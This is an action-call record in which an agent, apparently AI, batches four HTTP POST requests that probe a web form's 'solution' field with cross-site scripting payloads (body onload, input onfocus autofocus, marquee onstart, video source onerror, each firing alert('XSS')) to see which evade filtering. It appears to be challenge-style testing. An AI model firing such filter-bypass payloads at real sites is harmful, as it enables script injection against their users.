# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"remaining_payloads_4_5_8_9","next_movements":[{"content":"payload 1-7已测试完毕，继续4/5/8/9补全","id":"script_event_vector_test","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"xss_body_onload_result\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cbody onload=alert('XSS')\u003e 确认body onload回显结果\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"xss_input_onfocus_result\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cinput onfocus=alert('XSS') autofocus\u003e 确认input onfocus回显结果\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"xss_marquee_onstart\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cmarquee onstart=alert('XSS')\u003e 测试marquee onstart是否被过滤\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"xss_video_source_onerror\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cvideo\u003e\u003csource onerror=alert('XSS')\u003e 测试video source onerror是否被过滤\",\"depends_on\":[],\"allow_failure\":true}]"}
```

